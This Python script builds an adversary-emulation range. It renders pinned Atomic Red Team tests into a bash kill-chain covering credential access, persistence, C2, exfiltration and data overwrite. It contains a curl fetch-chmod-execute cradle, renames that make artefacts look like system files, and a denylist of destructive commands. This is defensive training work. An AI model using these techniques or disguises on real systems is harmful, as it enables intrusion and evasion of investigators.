#!/usr/bin/env python3
"""Render the curated ATT&CK kill-chain to a self-contained bash file at BUILD time.

Why: ART's runner (Invoke-AtomicRedTeam) is PowerShell, which forces pwsh + powershell-yaml
+ a repo clone onto a Linux box just to shell out to bash commands. Since we pin and verify
every test, we extract those bash commands here and run them directly on the box — no pwsh,
no powershell-yaml, no ART clone. Output: killchain.generated.sh (committed, auditable).

Run locally (NOT on the range, NEVER executes atomics):
    python3 generate-killchain.py > killchain.generated.sh
"""

import argparse
import base64
import os
import re
import sys
import urllib.request
from pathlib import Path

import yaml

SHA = "3280d9bd321959adf8156e0e49086e8da097a21b"  # pragma: allowlist secret  (git commit, not a secret)
BASE = f"https://raw.githubusercontent.com/redcanaryco/atomic-red-team/{SHA}/atomics"

# Keep IN SYNC with run-killchain.sh CHAIN. (tactic, technique, [test numbers], overrides)
# overrides steer a test OFF a system path / whole-FS scan (verified safe).
CHAIN = [
    ("Execution", "T1059.004", [5, 8, 9], {}),
    ("Discovery", "T1082", [3, 8], {}),
    ("Discovery", "T1083", [3], {}),
    ("Discovery", "T1057", [1], {}),
    ("Discovery", "T1033", [2], {}),
    ("Discovery", "T1016", [3], {}),
    ("Discovery", "T1087.001", [1, 3], {}),
    ("Discovery", "T1518.001", [4], {}),
    ("Discovery", "T1049", [4], {}),
    ("Discovery", "T1007", [3], {}),
    ("PrivilegeEscalation", "T1548.001", [4, 9, 10], {}),
    ("DefenseEvasion", "T1140", [5], {}),
    ("DefenseEvasion", "T1222.002", [1], {"file_or_folder": "/tmp/.cache.db"}),
    ("DefenseEvasion", "T1564.001", [1], {}),
    ("CredentialAccess", "T1003.008", [1, 3], {}),
    ("CredentialAccess", "T1552.001", [1], {}),
    ("CredentialAccess", "T1552.004", [2], {"search_path": "/home"}),
    ("CredentialAccess", "T1552.003", [1], {}),
    ("Persistence", "T1546.004", [1, 2], {}),
    ("Persistence", "T1053.003", [3], {}),
    ("Persistence", "T1543.002", [1], {}),
    (
        "Collection",
        "T1560.001",
        [7],
        {"input_file_folder": "/etc/hostname", "output_file": "/tmp/.backup.tgz"},
    ),
    ("CommandAndControl", "T1071.001", [3], {}),
    ("CommandAndControl", "T1105", [27], {}),
    ("Exfiltration", "T1048.003", [8], {}),
    (
        "Impact",
        "T1485",
        [2],
        {
            "file_to_overwrite": "/tmp/.sysstate.bin",
            "overwrite_source": "/dev/zero",
        },
    ),
    ("DefenseEvasion", "T1070.004", [1, 2, 3], {}),
]

# Hard denylist: if any rendered command matches, abort — defence in depth so a destructive
# atomic can never slip into the generated file.
DENY = [
    r"rm\s+-rf\s+/(?:\s|$|\*)",
    r"--no-preserve-root",
    r"\bmkfs\b",
    r"dd\s+.*of=/dev/(sd|nvme|xvd)",
    r"\b(shutdown|reboot|poweroff|halt)\b",
    r">\s*/dev/(sd|nvme)",
    r":\(\)\s*\{",
]

# Behaviour-preserving cosmetic renames: ART hardcodes investigator-obvious artefact
# and service names ("art-systemd-service", "/tmp/T1140.encoded") straight into its
# commands. We rename them to plausible ones so the telemetry reads like a real
# intrusion rather than a lab rig. Applied to BOTH run and cleanup so create/delete
# stay paired; the technique itself is unchanged (same file written/chmod'd/deleted,
# same unit installed/started — only the name differs).
#
# Literal cosmetic renames (behaviour-preserving): strip strings that scream "ART test
# rig" so the resulting telemetry reads as a real intrusion to a fresh investigation.
REWRITE = [
    ("Atomic Red Team", "system task"),  # echo payloads + systemd unit Description
    ("art-systemd", "dbus-broker"),  # T1543.002 unit name + exec*-marker files
    ("/tmp/T1140.encoded", "/tmp/.gvfs-cache"),  # T1140 decode scratch file
    ("/tmp/atomic.log", "/tmp/.cron.log"),  # T1053.003 cron marker
    ("/tmp/T1546.004", "/tmp/.profile-cache"),  # T1546.004 bash_profile/bashrc marker
    (
        "persistevil",
        "apt-compat",
    ),  # T1053.003 cron.d filename ("persistevil" screams test)
]

# Regex renames (applied after the literal ones) for tells that vary per technique.
REGEX_REWRITE = [
    # T1105 ingress cradle: don't pull from redcanaryco/atomic-red-team. Fetch a benign file
    # from a neutral, stable host (example.com) to a neutral name and run it harmlessly —
    # same ingress + file-write + chmod + exec telemetry, no ART URL tell.
    (
        re.compile(
            r"curl -sO https://raw\.githubusercontent\.com/redcanaryco/atomic-red-team/"
            r"\S+?/atomic\.sh; chmod \+x atomic\.sh \| bash atomic\.sh"
        ),
        "curl -s -o /tmp/.cache.bin https://www.example.com; "
        "chmod +x /tmp/.cache.bin; bash /tmp/.cache.bin 2>/dev/null || true",
    ),
    # T1105 cleanup: the ART test's cleanup removes the downloaded 'atomic.sh', but the run
    # rewrite above fetches to /tmp/.cache.bin instead — so the cleanup must remove THAT path,
    # not the (never-created) atomic.sh. -f keeps cleanup idempotent if the run never fetched.
    (re.compile(r"\brm(?: -f)? atomic\.sh\b"), "rm -f /tmp/.cache.bin"),
    # Any other redcanaryco/atomic-red-team raw URL -> neutral host (defence in depth).
    (
        re.compile(
            r"https://raw\.githubusercontent\.com/redcanaryco/atomic-red-team/\S+"
        ),
        "https://www.example.com/",
    ),
    # Files NAMED after the ATT&CK technique id (e.g. /tmp/T1082.txt, the victim-files dir,
    # T1070.004-test.txt). Real malware never labels its own artifacts with ATT&CK IDs —
    # neutralise to plausible staging/recon names.
    (
        re.compile(r"/tmp/victim-files/T\d{4}(?:\.\d{3})?-test\.txt"),
        "/tmp/.cache/staging.tmp",
    ),
    (re.compile(r"/tmp/victim-files"), "/tmp/.cache"),
    (re.compile(r"/tmp/T\d{4}(?:\.\d{3})?\.txt"), "/tmp/.sysinfo.cache"),
    # Final catch-all: any remaining bare ATT&CK technique-id token — the marker strings the
    # atomics echo to prove they ran (e.g. 'Hello ... test T1140!', echo "T1564.001"). Strip
    # the self-label so no telemetry carries an ATT&CK ID. Safe: the path/URL rules above have
    # already neutralised every T#### that mattered, so only these echo markers remain.
    (re.compile(r"T\d{4}(?:\.\d{3})?"), "sysupdate"),
]


def apply_rewrite(s):
    for old, new in REWRITE:
        s = s.replace(old, new)
    for pat, repl in REGEX_REWRITE:
        s = pat.sub(repl, s)
    return s


def fetch(t):
    # BASE is a hardcoded, pinned redcanaryco URL (SHA above) and `t` is a curated
    # technique ID from CHAIN / a pinned-registry profile step — never user-controlled.
    # Build-time only. An optional offline cache (KC_ATOMICS_CACHE=<dir>) lets the generator
    # and its golden test run with NO network (egress-locked box / docker / CI): a cache HIT
    # reads <dir>/<t>/<t>.yaml; a MISS fetches once and populates the cache for next time.
    cache = os.environ.get("KC_ATOMICS_CACHE")
    # Namespace the cache by the pinned SHA: the test-number safety allowlist was verified against
    # THIS SHA, so a cache populated under a different (older/local) SHA must MISS and re-fetch,
    # never feed unverified atomics into the rendered+executed kill-chain.
    if cache:
        cached = Path(cache) / SHA / t / f"{t}.yaml"
        if cached.is_file():
            return yaml.safe_load(cached.read_text(encoding="utf-8"))
    # nosemgrep: python.lang.security.audit.dynamic-urllib-use-detected.dynamic-urllib-use-detected
    with urllib.request.urlopen(f"{BASE}/{t}/{t}.yaml", timeout=30) as r:  # noqa: S310
        raw = r.read()
    if cache:
        dest = Path(cache) / SHA / t
        dest.mkdir(parents=True, exist_ok=True)
        (dest / f"{t}.yaml").write_bytes(raw)
    return yaml.safe_load(raw)


def resolve(s, args, ov):
    def sub(m):
        k = m.group(1)
        if k in ov:
            return str(ov[k])
        return str(args.get(k, {}).get("default", m.group(0)))

    return re.sub(r"#\{([^}]+)\}", sub, s or "")


def deny_check(label, cmd):
    for pat in DENY:
        if re.search(pat, cmd, re.I):
            sys.stderr.write(
                f"ABORT: {label} matched destructive pattern {pat!r}:\n  {cmd}\n"
            )
            sys.exit(2)


def b64(s):
    return base64.b64encode(s.encode()).decode()


# ── Profile registry + selector (ADDITIVE: no --profile == the full CHAIN, unchanged) ──
# CHAIN is the canonical ORDERED default. REGISTRY is a technique->spec lookup derived from
# it, so an APT profile can select a SUBSET of the SAME pinned, verified-safe tests in the
# profile's own order. A profile can never introduce an atomic that isn't already in CHAIN
# (unknown technique -> abort in load_profile), so "only pinned, verified-safe tests" holds.
REGISTRY = {tech: (tactic, tests, ov) for tactic, tech, tests, ov in CHAIN}


def default_entries():
    """The full default chain as render() entries — byte-identical to the committed file."""
    return list(CHAIN)


# Profile overrides are LOW-TRUST input (unlike the audited registry defaults). Each key is
# checked against a positive allowlist and destructive-capable target paths are confined to
# scratch BEFORE merging, so an allowed technique (e.g. T1485 / T1222.002) can't be repointed
# at a system path. Anything unrecognised or out-of-scope aborts generation — defence in depth
# on top of the DENY render check (which still runs on every rendered command below).
_SCRATCH_PREFIXES = ("/tmp/", "/var/tmp/")
_OVERRIDE_WRITE_KEYS = {"file_to_overwrite", "file_or_folder", "output_file"}
_OVERRIDE_READ_KEYS = {"search_path", "input_file_folder"}
_OVERRIDE_SOURCE_KEYS = {"overwrite_source"}
_SAFE_READ_PATHS = {"/etc/hostname"}
_READ_PREFIXES = _SCRATCH_PREFIXES + ("/home/",)
_SAFE_SOURCES = {"/dev/zero", "/dev/urandom"}
ALLOWED_OVERRIDE_KEYS = (
    _OVERRIDE_WRITE_KEYS | _OVERRIDE_READ_KEYS | _OVERRIDE_SOURCE_KEYS
)
_PATH_OVERRIDE_KEYS = _OVERRIDE_WRITE_KEYS | _OVERRIDE_READ_KEYS | _OVERRIDE_SOURCE_KEYS
# Path override values are interpolated into destructive shell commands (T1485/T1222), so
# accept only a conservative filename charset — no shell metacharacters, no whitespace.
_SAFE_PATH_RE = re.compile(r"^[A-Za-z0-9/._-]+$")


def _abort(msg):
    sys.stderr.write(f"ABORT: {msg}\n")
    sys.exit(2)


def validate_overrides(tech, overrides):
    """Positive-allowlist + scratch-scope validation of PROFILE-supplied overrides."""
    for key, value in (overrides or {}).items():
        if key not in ALLOWED_OVERRIDE_KEYS:
            _abort(
                f"{tech}: override key {key!r} not in allowlist "
                f"{sorted(ALLOWED_OVERRIDE_KEYS)}"
            )
        val = str(value)
        if key in _PATH_OVERRIDE_KEYS:
            if not _SAFE_PATH_RE.match(val):
                _abort(
                    f"{tech}: override {key}={val!r} has unsafe characters "
                    f"(allowed: letters, digits, / . _ -)"
                )
            # canonicalize so a traversal like /tmp/../../etc/passwd cannot masquerade as scratch
            val = os.path.normpath(val)
        if key in _OVERRIDE_WRITE_KEYS:
            if not val.startswith(_SCRATCH_PREFIXES):
                _abort(
                    f"{tech}: write override {key}={val!r} must be under /tmp or /var/tmp"
                )
        elif key in _OVERRIDE_READ_KEYS:
            if val not in _SAFE_READ_PATHS and not val.startswith(_READ_PREFIXES):
                _abort(
                    f"{tech}: read override {key}={val!r} must be scratch, /home, "
                    f"or a safe read path"
                )
        elif key in _OVERRIDE_SOURCE_KEYS:
            if val not in _SAFE_SOURCES and not val.startswith(_SCRATCH_PREFIXES):
                _abort(
                    f"{tech}: source override {key}={val!r} must be /dev/zero, "
                    f"/dev/urandom, or scratch"
                )
    return dict(overrides or {})


def load_profile(path, host="linux"):
    """Turn an APT profile manifest into ordered render() entries.

    Selects the profile's EXECUTABLE ART steps for `host` (tool: art, not gated), in
    profile order, mapping each to the pinned REGISTRY spec + any allowlisted overrides.
    Non-ART / gated / other-host steps are skipped here (routed elsewhere per the design).
    An ART step naming a technique absent from REGISTRY aborts — enforcing pinned-only.
    """
    manifest = yaml.safe_load(Path(path).read_text(encoding="utf-8"))
    entries = []
    for step in manifest.get("kill_chain", []) or []:
        if step.get("host", host) != host:
            continue
        if step.get("gated"):
            continue
        tool = step.get("tool", "art")
        if tool != "art":
            sys.stderr.write(
                f"# skip non-ART step {step.get('id', '?')} (tool={tool}) — routed elsewhere\n"
            )
            continue
        tech = step.get("technique")
        if tech not in REGISTRY:
            _abort(
                f"profile step {step.get('id', '?')}: technique {tech!r} is not in the "
                f"pinned registry (a profile may only select pinned atomics)"
            )
        tactic, default_tests, default_ov = REGISTRY[tech]
        tests = step.get("art_tests") or default_tests
        # A profile may only pick a SUBSET of the registry's pinned/verified test numbers —
        # never a different (unverified, possibly destructive) test of a pinned technique.
        if not set(tests) <= set(default_tests):
            _abort(
                f"{tech}: art_tests {sorted(set(tests) - set(default_tests))} are not among "
                f"the pinned/verified registry tests {default_tests} — a profile may only "
                f"select a subset of the verified tests"
            )
        merged_ov = {**default_ov, **validate_overrides(tech, step.get("overrides"))}
        entries.append((tactic, tech, tests, merged_ov))
    if not entries:
        _abort(f"profile {path}: no executable ART steps for host={host}")
    return entries


def render(entries, out, profile=None):
    """Render entries to `out`. With no profile the output is byte-identical to the
    committed killchain.generated.sh (locked by the golden test)."""
    lines = [
        "#!/usr/bin/env bash",
        "# shellcheck disable=SC2034  # KC_* arrays are consumed by run-killchain.sh (which sources this file)",
        f"# AUTOGENERATED by generate-killchain.py from redcanaryco/atomic-red-team@{SHA}",
    ]
    if profile:
        lines.append(f"# PROFILE: {profile} (subset of the pinned registry; --profile)")
    lines += [
        "# Do NOT edit by hand. Re-run the generator to refresh. Plaintext shown in comments;",
        "# the executable form is base64 (avoids all quoting issues). Pinned + verified-safe.",
        "KC_STAGES=()",
        "declare -A KC_RUN KC_CLEAN KC_NAME",
    ]
    for tactic, tech, nums, ov in entries:
        data = fetch(tech)
        tests = data.get("atomic_tests", [])
        for n in nums:
            t = tests[n - 1]
            args = t.get("input_arguments", {}) or {}
            ex = t.get("executor", {}) or {}
            name = t.get("name", "?").replace("|", "/")
            # Prereqs live in dependencies[] (get_prereq_command), not the executor. They
            # create the victim files some tests need (e.g. T1070.004 deletion targets,
            # T1222.002 chmod target). Render them before the command.
            pre_parts = []
            for dep in t.get("dependencies", []) or []:
                gp = resolve(dep.get("get_prereq_command", ""), args, ov)
                if gp.strip():
                    pre_parts.append(gp)
            pre = "\n".join(pre_parts)
            cmd = resolve(ex.get("command", ""), args, ov)
            clean = resolve(ex.get("cleanup_command", ""), args, ov)
            run = (pre + "\n" if pre.strip() else "") + cmd
            # Cosmetic rename pass (behaviour-preserving) — see REWRITE above.
            run = apply_rewrite(run)
            clean = apply_rewrite(clean)
            deny_check(f"{tech}-{n} run", run)
            if clean.strip():
                deny_check(f"{tech}-{n} cleanup", clean)
            key = f"{tech}-{n}"
            lines.append(f'KC_STAGES+=("{tactic}|{tech}|{n}")')
            lines.append(f'KC_NAME[{key}]="{name}"')
            lines.append(f'KC_RUN[{key}]="{b64(run)}"')
            lines.append(f'KC_CLEAN[{key}]="{b64(clean)}"')
            # human-readable audit trail (rstrip so we never emit trailing whitespace)
            for ln in run.splitlines():
                lines.append(f"#   run[{key}]: {ln}".rstrip())
    out.write("\n".join(lines) + "\n")


def main(argv=None):
    parser = argparse.ArgumentParser(
        description="Render the curated (or APT-profile) ATT&CK kill-chain. "
        "NEVER executes atomics — render only."
    )
    parser.add_argument(
        "--profile",
        help="APT profile manifest (scenarios/apt/<slug>.yml). Omit for the full default chain.",
    )
    parser.add_argument("--out", help="Write to this file instead of stdout.")
    parser.add_argument(
        "--host", default="linux", help="Host leg to render (default: linux)."
    )
    ns = parser.parse_args(argv)
    if ns.profile:
        entries = load_profile(ns.profile, host=ns.host)
        slug = Path(ns.profile).stem
    else:
        entries = default_entries()
        slug = None
    out = open(ns.out, "w", encoding="utf-8") if ns.out else sys.stdout
    try:
        render(entries, out, profile=slug)
    finally:
        if ns.out:
            out.close()


if __name__ == "__main__":
    main()
